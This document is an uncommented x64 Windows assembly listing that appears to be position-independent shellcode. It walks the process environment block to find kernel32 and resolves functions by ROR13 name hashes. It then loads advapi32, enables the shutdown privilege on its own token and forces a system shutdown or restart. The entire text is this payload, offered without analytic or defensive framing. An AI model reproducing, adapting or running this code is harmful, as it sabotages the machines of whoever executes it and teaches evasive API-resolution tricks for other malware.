start:
    cld
    push rbp
    push rbx
    push rsi
    push rdi
    push r12
    push r13
    push r14
    push r15
    mov rbp, rsp
    sub rsp, 4096
    and rsp, 0xFFFFFFFFFFFFFFF0

peb_walk:
    mov rcx, 0x60
    mov r8, qword ptr gs:[rcx]
    mov rdi, [r8 + 0x18]
    mov rdi, [rdi + 0x30]

find_k32:
    mov rbx, [rdi + 0x10]
    mov rsi, [rdi + 0x40]
    mov rdi, [rdi]
    cmp byte ptr [rsi + 24], 0
    jne find_k32
    mov dl, 0x4b
    cmp byte ptr [rsi], dl
    jne find_k32
    mov r12, rbx

get_k32_apis:
    mov rcx, r12
    mov r8d, 0xec0e4e8e
    call lookup_api
    mov [rbp - 8], rax

    mov rcx, r12
    mov r8d, 0x0ffd97fb
    call lookup_api
    mov [rbp - 16], rax

    mov rcx, r12
    mov r8d, 0x7b8f17e6
    call lookup_api
    mov [rbp - 24], rax

load_advapi32:
    mov rax, 0x3233697061766461
    mov [rbp - 512], rax
    mov dword ptr [rbp - 504], 0x6c6c642e
    mov byte ptr [rbp - 500], 0
    lea rcx, [rbp - 512]
    sub rsp, 32
    call [rbp - 8]
    add rsp, 32
    mov r11, rax

get_advapi32_apis:
    mov rcx, r11
    mov r8d, 0x591ea70f
    call lookup_api
    mov [rbp - 72], rax

    mov rcx, r11
    mov r8d, 0x97e8c2a2
    call lookup_api
    mov [rbp - 80], rax

    mov rcx, r11
    mov r8d, 0x24488a0f
    call lookup_api
    mov [rbp - 88], rax

    mov rcx, r11
    mov r8d, 0x315a3df7
    call lookup_api
    mov [rbp - 96], rax

execute_payload:
    mov rax, 0x6f64747568536553
    mov [rbp - 256], rax
    mov rax, 0x6c69766972506e77
    mov [rbp - 248], rax
    mov dword ptr [rbp - 240], 0x00656765

    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

    mov rcx, rax
    mov edx, 0x28
    lea r8, [rbp - 112]
    sub rsp, 32
    call [rbp - 72]
    add rsp, 32
    test eax, eax
    jz shutdown_initiate

    xor rcx, rcx
    lea rdx, [rbp - 256]
    lea r8, [rbp - 124]
    sub rsp, 32
    call [rbp - 80]
    add rsp, 32
    test eax, eax
    jz close_token

    mov dword ptr [rbp - 128], 1
    mov dword ptr [rbp - 116], 2

    mov rcx, [rbp - 112]
    xor edx, edx
    lea r8, [rbp - 128]
    xor r9, r9
    sub rsp, 48
    mov qword ptr [rsp + 32], 0
    mov qword ptr [rsp + 40], 0
    call [rbp - 88]
    add rsp, 48

close_token:
    mov rcx, [rbp - 112]
    sub rsp, 32
    call [rbp - 16]
    add rsp, 32

shutdown_initiate:
    xor ecx, ecx
    xor edx, edx
    xor r8d, r8d
    mov r9d, 0x20b
    sub rsp, 48
    mov dword ptr [rsp + 32], 0x80080000
    call [rbp - 96]
    add rsp, 48

    jmp ti_done

ti_done:
    mov rsp, rbp
    pop r15
    pop r14
    pop r13
    pop r12
    pop rdi
    pop rsi
    pop rbx
    pop rbp
    ret

lookup_api:
    push rbx
    push rdi
    push rsi
    push r12

    mov rbx, rcx
    mov eax, [rbx + 0x3C]
    mov edi, [rbx + rax + 0x88]
    add rdi, rbx

    mov ecx, [rdi + 0x18]
    mov eax, [rdi + 0x20]
    add rax, rbx
    mov r12, rax

ti_name_scan:
    jecxz ti_api_miss
    dec ecx
    mov esi, [r12 + rcx * 4]
    add rsi, rbx
    xor eax, eax
    xor edx, edx

ti_ror13_loop:
    lodsb
    test al, al
    jz ti_hash_cmp
    ror edx, 13
    add edx, eax
    jmp ti_ror13_loop

ti_hash_cmp:
    cmp edx, r8d
    jne ti_name_scan

    mov eax, [rdi + 0x24]
    add rax, rbx
    movzx ecx, word ptr [rax + rcx * 2]

    mov eax, [rdi + 0x1C]
    add rax, rbx
    mov eax, [rax + rcx * 4]
    add rax, rbx

    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret

ti_api_miss:
    xor rax, rax
    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret
